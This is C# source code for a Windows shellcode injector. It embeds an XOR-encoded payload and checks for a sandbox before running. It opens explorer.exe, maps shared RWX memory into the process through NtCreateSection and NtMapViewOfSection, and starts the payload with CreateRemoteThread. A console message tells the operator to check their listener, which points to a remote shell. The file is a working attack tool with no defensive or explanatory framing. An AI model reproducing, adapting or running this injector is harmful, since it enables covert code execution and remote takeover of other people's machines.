using System;
using System.Diagnostics;
using System.Linq;
using System.Runtime.InteropServices;

namespace RemoteShinjectLowlevel
{
    class Program
    {
        // FOR DEBUGGING
        [DllImport("kernel32.dll")]
        static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out IntPtr lpNumberOfBytesRead);

        [DllImport("msvcrt.dll", CallingConvention = CallingConvention.Cdecl)]
        static extern int memcmp(byte[] b1, byte[] b2, long count);

        static bool ByteArrayCompare(byte[] b1, byte[] b2)
        {
            return b1.Length == b2.Length && memcmp(b1, b2, b1.Length) == 0;
        }
        // END DEBUGGING

        public const uint ProcessAllFlags = 0x001F0FFF;
        public const uint GenericAll = 0x10000000;
        public const uint PageReadWrite = 0x04;
        public const uint PageReadExecute = 0x20;
        public const uint PageReadWriteExecute = 0x40;
        public const uint SecCommit = 0x08000000;

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);


        [DllImport("ntdll.dll", SetLastError = true)]
        static extern UInt32 NtCreateSection(ref IntPtr SectionHandle, UInt32 DesiredAccess, IntPtr ObjectAttributes, ref UInt32 MaximumSize,
            UInt32 SectionPageProtection, UInt32 AllocationAttributes, IntPtr FileHandle);

        [DllImport("ntdll.dll", SetLastError = true)]
        static extern uint NtMapViewOfSection(IntPtr SectionHandle, IntPtr ProcessHandle, ref IntPtr BaseAddress, IntPtr ZeroBits, IntPtr CommitSize,
            out ulong SectionOffset, out uint ViewSize, uint InheritDisposition, uint AllocationType, uint Win32Protect);

        [DllImport("ntdll.dll", SetLastError = true)]
        static extern uint NtUnmapViewOfSection(IntPtr hProc, IntPtr baseAddr);

        [DllImport("ntdll.dll", ExactSpelling = true, SetLastError = false)]
        static extern int NtClose(IntPtr hObject);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocExNuma(IntPtr hProcess, IntPtr lpAddress, uint dwSize, UInt32 flAllocationType, UInt32 flProtect, UInt32 nndPreferred);

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();

        static void Main(string[] args)
        {
            // Sandbox evasion
            IntPtr mem = VirtualAllocExNuma(GetCurrentProcess(), IntPtr.Zero, 0x1000, 0x3000, 0x4, 0);
            if (mem == null)
            {
                return;
            }

            // Shellcode
            byte[] buf = new byte[510] { 0xae, 0x1a, 0xd1, 0xb6, 0xa2, 0xba, 0x9e, 0x52, 0x52, 0x52, 0x13, 0x03, 0x13, 0x02, 0x00, 0x1a, 0x63, 0x80, 0x03, 0x04, 0x37, 0x1a, 0xd9, 0x00, 0x32, 0x1a, 0xd9, 0x00, 0x4a, 0x1a, 0xd9, 0x00, 0x72, 0x1a, 0xd9, 0x20, 0x02, 0x1a, 0x5d, 0xe5, 0x18, 0x18, 0x1f, 0x63, 0x9b, 0x1a, 0x63, 0x92, 0xfe, 0x6e, 0x33, 0x2e, 0x50, 0x7e, 0x72, 0x13, 0x93, 0x9b, 0x5f, 0x13, 0x53, 0x93, 0xb0, 0xbf, 0x00, 0x13, 0x03, 0x1a, 0xd9, 0x00, 0x72, 0xd9, 0x10, 0x6e, 0x1a, 0x53, 0x82, 0x34, 0xd3, 0x2a, 0x4a, 0x59, 0x50, 0x5d, 0xd7, 0x20, 0x52, 0x52, 0x52, 0xd9, 0xd2, 0xda, 0x52, 0x52, 0x52, 0x1a, 0xd7, 0x92, 0x26, 0x35, 0x1a, 0x53, 0x82, 0xd9, 0x1a, 0x4a, 0x16, 0xd9, 0x12, 0x72, 0x1b, 0x53, 0x82, 0x02, 0xb1, 0x04, 0x1a, 0xad, 0x9b, 0x13, 0xd9, 0x66, 0xda, 0x1f, 0x63, 0x9b, 0x1a, 0x53, 0x84, 0x1a, 0x63, 0x92, 0xfe, 0x13, 0x93, 0x9b, 0x5f, 0x13, 0x53, 0x93, 0x6a, 0xb2, 0x27, 0xa3, 0x1e, 0x51, 0x1e, 0x76, 0x5a, 0x17, 0x6b, 0x83, 0x27, 0x8a, 0x0a, 0x16, 0xd9, 0x12, 0x76, 0x1b, 0x53, 0x82, 0x34, 0x13, 0xd9, 0x5e, 0x1a, 0x16, 0xd9, 0x12, 0x4e, 0x1b, 0x53, 0x82, 0x13, 0xd9, 0x56, 0xda, 0x1a, 0x53, 0x82, 0x13, 0x0a, 0x13, 0x0a, 0x0c, 0x0b, 0x08, 0x13, 0x0a, 0x13, 0x0b, 0x13, 0x08, 0x1a, 0xd1, 0xbe, 0x72, 0x13, 0x00, 0xad, 0xb2, 0x0a, 0x13, 0x0b, 0x08, 0x1a, 0xd9, 0x40, 0xbb, 0x19, 0xad, 0xad, 0xad, 0x0f, 0x1b, 0xec, 0x25, 0x21, 0x60, 0x0d, 0x61, 0x60, 0x52, 0x52, 0x13, 0x04, 0x1b, 0xdb, 0xb4, 0x1a, 0xd3, 0xbe, 0xf2, 0x53, 0x52, 0x52, 0x1b, 0xdb, 0xb7, 0x1b, 0xee, 0x50, 0x52, 0x53, 0xe9, 0x92, 0xfa, 0x7f, 0xfe, 0x13, 0x06, 0x1b, 0xdb, 0xb6, 0x1e, 0xdb, 0xa3, 0x13, 0xe8, 0x1e, 0x25, 0x74, 0x55, 0xad, 0x87, 0x1e, 0xdb, 0xb8, 0x3a, 0x53, 0x53, 0x52, 0x52, 0x0b, 0x13, 0xe8, 0x7b, 0xd2, 0x39, 0x52, 0xad, 0x87, 0x38, 0x58, 0x13, 0x0c, 0x02, 0x02, 0x1f, 0x63, 0x9b, 0x1f, 0x63, 0x92, 0x1a, 0xad, 0x92, 0x1a, 0xdb, 0x90, 0x1a, 0xad, 0x92, 0x1a, 0xdb, 0x93, 0x13, 0xe8, 0xb8, 0x5d, 0x8d, 0xb2, 0xad, 0x87, 0x1a, 0xdb, 0x95, 0x38, 0x42, 0x13, 0x0a, 0x1e, 0xdb, 0xb0, 0x1a, 0xdb, 0xab, 0x13, 0xe8, 0xcb, 0xf7, 0x26, 0x33, 0xad, 0x87, 0xd7, 0x92, 0x26, 0x58, 0x1b, 0xad, 0x9c, 0x27, 0xb7, 0xba, 0xc1, 0x52, 0x52, 0x52, 0x1a, 0xd1, 0xbe, 0x42, 0x1a, 0xdb, 0xb0, 0x1f, 0x63, 0x9b, 0x38, 0x56, 0x13, 0x0a, 0x1a, 0xdb, 0xab, 0x13, 0xe8, 0x50, 0x8b, 0x9a, 0x0d, 0xad, 0x87, 0xd1, 0xaa, 0x52, 0x2c, 0x07, 0x1a, 0xd1, 0x96, 0x72, 0x0c, 0xdb, 0xa4, 0x38, 0x12, 0x13, 0x0b, 0x3a, 0x52, 0x42, 0x52, 0x52, 0x13, 0x0a, 0x1a, 0xdb, 0xa0, 0x1a, 0x63, 0x9b, 0x13, 0xe8, 0x0a, 0xf6, 0x01, 0xb7, 0xad, 0x87, 0x1a, 0xdb, 0x91, 0x1b, 0xdb, 0x95, 0x1f, 0x63, 0x9b, 0x1b, 0xdb, 0xa2, 0x1a, 0xdb, 0x88, 0x1a, 0xdb, 0xab, 0x13, 0xe8, 0x50, 0x8b, 0x9a, 0x0d, 0xad, 0x87, 0xd1, 0xaa, 0x52, 0x2f, 0x7a, 0x0a, 0x13, 0x05, 0x0b, 0x3a, 0x52, 0x12, 0x52, 0x52, 0x13, 0x0a, 0x38, 0x52, 0x08, 0x13, 0xe8, 0x59, 0x7d, 0x5d, 0x62, 0xad, 0x87, 0x05, 0x0b, 0x13, 0xe8, 0x27, 0x3c, 0x1f, 0x33, 0xad, 0x87, 0x1b, 0xad, 0x9c, 0xbb, 0x6e, 0xad, 0xad, 0xad, 0x1a, 0x53, 0x91, 0x1a, 0x7b, 0x94, 0x1a, 0xd7, 0xa4, 0x27, 0xe6, 0x13, 0xad, 0xb5, 0x0a, 0x38, 0x52, 0x0b, 0x1b, 0x95, 0x90, 0xa2, 0xe7, 0xf0, 0x04, 0xad, 0x87 };
            // End Shellcode


            // Decoding
            // XOR decoding
            for (int i = 0; i < buf.Length; i++)
            {
                buf[i] = (byte)(buf[i] ^ 0x52);
            }
            // End Decoding


            int len = buf.Length;
            uint uLen = (uint)len;

            // Get a handle on the local process
            IntPtr lHandle = Process.GetCurrentProcess().Handle;
            Console.WriteLine($"Got handle {lHandle} on local process.");

            // Grab the right PID
            string targetedProc = "explorer"; //change :)
            int procId = Process.GetProcessesByName(targetedProc).First().Id;

            // Get a handle on the remote process
            IntPtr pHandle = OpenProcess(ProcessAllFlags, false, procId);
            Console.WriteLine($"Got handle {pHandle} on PID {procId} ({targetedProc}).");

            // Create a RWX memory section with the size of the payload using 'NtCreateSection'
            IntPtr sHandle = new IntPtr();
            long cStatus = NtCreateSection(ref sHandle, GenericAll, IntPtr.Zero, ref uLen, PageReadWriteExecute, SecCommit, IntPtr.Zero);
            Console.WriteLine($"Created new shared memory section with handle {sHandle}. Success: {cStatus == 0}.");

            // Map a view of the created section (sHandle) for the LOCAL process using 'NtMapViewOfSection'
            IntPtr baseAddrL = new IntPtr();
            uint viewSizeL = uLen;
            ulong sectionOffsetL = new ulong();
            long mStatusL = NtMapViewOfSection(sHandle, lHandle, ref baseAddrL, IntPtr.Zero, IntPtr.Zero, out sectionOffsetL, out viewSizeL, 2, 0, PageReadWrite);
            Console.WriteLine($"Mapped local memory section with base address {baseAddrL} (viewsize: {viewSizeL}, offset: {sectionOffsetL}). Success: {mStatusL == 0}.");

            // Map a view of the same section for the specified REMOTE process (pHandle) using 'NtMapViewOfSection'
            IntPtr baseAddrR = new IntPtr();
            uint viewSizeR = uLen;
            ulong sectionOffsetR = new ulong();
            long mStatusR = NtMapViewOfSection(sHandle, pHandle, ref baseAddrR, IntPtr.Zero, IntPtr.Zero, out sectionOffsetR, out viewSizeR, 2, 0, PageReadExecute);
            Console.WriteLine($"Mapped remote memory section with base address {baseAddrR} (viewsize: {viewSizeR}, offset: {sectionOffsetR}). Success: {mStatusR == 0}.");
            //
            // Copy shellcode to locally mapped view, which will be reflected in the remote mapping
            Marshal.Copy(buf, 0, baseAddrL, len);
            Console.WriteLine($"Copied shellcode to locally mapped memory at address {baseAddrL}.");

            // DEBUG: Read memory at remote address and verify it's the same as the intended shellcode
            byte[] remoteMemory = new byte[len];
            IntPtr noBytesRead = new IntPtr();
            bool result = ReadProcessMemory(pHandle, baseAddrR, remoteMemory, remoteMemory.Length, out noBytesRead);
            bool sameSame = ByteArrayCompare(buf, remoteMemory);
            Console.WriteLine($"DEBUG: Checking if shellcode is correctly placed remotely...");
            if (sameSame != true)
            {
                Console.WriteLine("DEBUG: NOT THE SAME! ABORTING EXECUTION.");
                return;
            }
            else
            {
                Console.WriteLine("DEBUG: OK.");
            }
            // END DEBUG

            // Execute the remotely mapped memory using 'CreateRemoteThread' (EWWW high-level APIs!!!)
            if (CreateRemoteThread(pHandle, IntPtr.Zero, 0, baseAddrR, IntPtr.Zero, 0, IntPtr.Zero) != IntPtr.Zero)
            {
                Console.WriteLine("Injection done! Check your listener!");
            }
            else
            {
                Console.WriteLine("Injection failed!");
            }

            // Unmap the locally mapped section view using 'NtUnMapViewOfSection'
            uint uStatusL = NtUnmapViewOfSection(lHandle, baseAddrL);
            Console.WriteLine($"Unmapped local memory section. Success: {uStatusL == 0}.");

            // Close the section
            int clStatus = NtClose(sHandle);
            Console.WriteLine($"Closed memory section. Success: {clStatus == 0}.");
        }
    }
}
